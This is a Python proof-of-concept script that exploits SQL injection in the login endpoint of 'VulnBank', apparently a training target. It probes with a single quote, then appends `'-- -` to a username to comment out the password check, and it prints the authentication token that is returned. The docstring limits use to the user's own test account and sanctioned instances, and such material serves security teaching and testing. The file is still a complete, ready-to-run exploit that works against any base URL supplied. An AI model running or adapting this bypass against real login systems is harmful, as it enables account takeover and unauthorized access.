#!/usr/bin/env python3
"""
Demonstrate the SQL injection auth bypass on VulnBank's /login.

The login query drops the username straight into SQL, so a comment sequence in
the username lets us end the query early and skip the password check.

This PoC stays ethical on purpose: it bypasses the password for an account *you
name* (use your own test account). It does not use `OR 1=1`, which would log you
in as the first row in the table — usually the admin, i.e. someone else's account.

It runs three steps so the writeup can show cause and effect:
  1. baseline — your username with a wrong password (should fail)
  2. probe    — a single quote in the username (a SQL error means it's injectable)
  3. bypass   — username + `'-- -` to comment out the password check (should succeed)

Authorized use only: your own local instance or a sanctioned training target.

Example:
    python3 sqli_login.py --base https://vulnbank.org --username sj_test_xxxx
"""

import argparse
import json
import urllib.request
import urllib.error


def login(base_url, username, password, timeout):
    """POST credentials to /login. Return (status, parsed_body)."""
    url = base_url.rstrip("/") + "/login"
    data = json.dumps({"username": username, "password": password}).encode()
    request = urllib.request.Request(
        url, data=data,
        headers={"Content-Type": "application/json", "User-Agent": "day02-sqli"},
    )
    try:
        with urllib.request.urlopen(request, timeout=timeout) as response:
            return response.status, json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as error:
        body = error.read() or b"{}"
        try:
            return error.code, json.loads(body)
        except json.JSONDecodeError:
            return error.code, {}


def show(label, status, body):
    """Print one step's result, and the token if the server issued one."""
    message = body.get("message") or body.get("error", "")
    print(f"[{label}] HTTP {status} | {str(message)[:90]}")
    token = body.get("token")
    if token:
        print(f"         -> token issued (auth bypassed): {token[:32]}...")


def main():
    parser = argparse.ArgumentParser(description="SQLi auth-bypass PoC for VulnBank /login.")
    parser.add_argument("--base", required=True)
    parser.add_argument("--username", required=True, help="your own test account username")
    parser.add_argument("--timeout", type=float, default=25.0)
    args = parser.parse_args()

    print("1) baseline - correct username, wrong password")
    status, body = login(args.base, args.username, "definitely_wrong_pw", args.timeout)
    show("baseline", status, body)

    print("\n2) probe - single quote to detect injection")
    status, body = login(args.base, args.username + "'", "x", args.timeout)
    show("probe", status, body)

    print("\n3) bypass - comment out the password check (own account only)")
    status, body = login(args.base, args.username + "'-- -", "ignored", args.timeout)
    show("bypass", status, body)

    if body.get("token"):
        print("\nRESULT: VULNERABLE - password check bypassed")
    else:
        print("\nRESULT: not bypassed")


if __name__ == "__main__":
    main()
